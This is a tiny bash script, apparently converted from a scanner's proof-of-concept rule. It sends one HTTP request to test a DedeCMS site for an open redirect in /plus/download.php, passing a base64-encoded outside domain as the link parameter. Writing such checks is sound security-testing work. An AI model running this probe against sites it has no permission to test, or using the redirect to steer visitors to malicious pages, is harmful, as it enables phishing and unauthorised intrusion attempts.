#!/bin/bash
# Converted from pocs\dedecms-url-redirection.yml


echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/plus/download.php?open=1&link=aHR0cHM6Ly93d3cuZHUxeDNyMTIuY29t"
